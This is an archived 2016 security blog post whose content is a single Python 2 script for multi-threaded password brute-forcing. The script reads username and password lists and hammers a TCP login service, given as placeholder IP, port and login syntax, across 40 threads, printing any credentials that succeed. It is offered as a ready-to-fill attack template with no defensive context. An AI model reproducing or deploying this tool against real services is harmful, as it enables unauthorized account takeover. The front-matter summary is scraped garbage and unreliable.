---
title: Multi-Threaded Brute Forcer
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/Multi-Threaded_Brute_Forcer.html
published_at: '2016-01-21'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- python
- brute
summary: 1234567891011121314151617181920212223242526272829303132333435363738394041424344454647484950515253545556575859606162#!/usr/bin/python
  import threadingimport Queu...
license: 版权归原作者所有
content_hash: sha256:2cc7919a3d67e4a3926d6fdeab97dd6f2dc65547f1ec4c465c87d0fa112de1d1
---

> **原文标题**：Multi-Threaded Brute Forcer
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/Multi-Threaded_Brute_Forcer.html>
> **发布日期**：2016-01-21 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

```python
#!/usr/bin/python

import threading
import Queue
import socket

usernameList = open('users.txt','r').read().splitlines()
passwordList = open('passwords.txt','r').read().splitlines()

class WorkerThread(threading.Thread) :

  def __init__(self, queue, tid) :
    threading.Thread.__init__(self)
    self.queue = queue
    self.tid = tid

  def run(self) :
    while True :
      username = None

      try :
        username = self.queue.get(timeout=1)

      except  Queue.Empty :
        return

      try :
        for password in passwordList:
                                  tcpSocket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                                  tcpSocket.connect(('### IP Address ###',### Port ###))
                                  tcpSocket.recv(1024)
                                  tcpSocket.send("### Syntax that allows login ###")
                                  if '### Fail Response ###' in tcpSocket.recv(1024):
                                          tcpSocket.close()
                                          print "Failed " + username + "/" + password
                                  else:
                                          print "[+] Successful Login! Username: " + username + " Password: " + password
      except :
        raise

      self.queue.task_done()

queue = Queue.Queue()

threads = []
for i in range(1, 40) : # Number of threads
  worker = WorkerThread(queue, i)
  worker.setDaemon(True)
  worker.start()
  threads.append(worker)

for username in usernameList :
  queue.put(username)     # Push usernames onto queue

queue.join()

# wait for all threads to exit

for item in threads :
  item.join()

print "Testing Complete!"
```
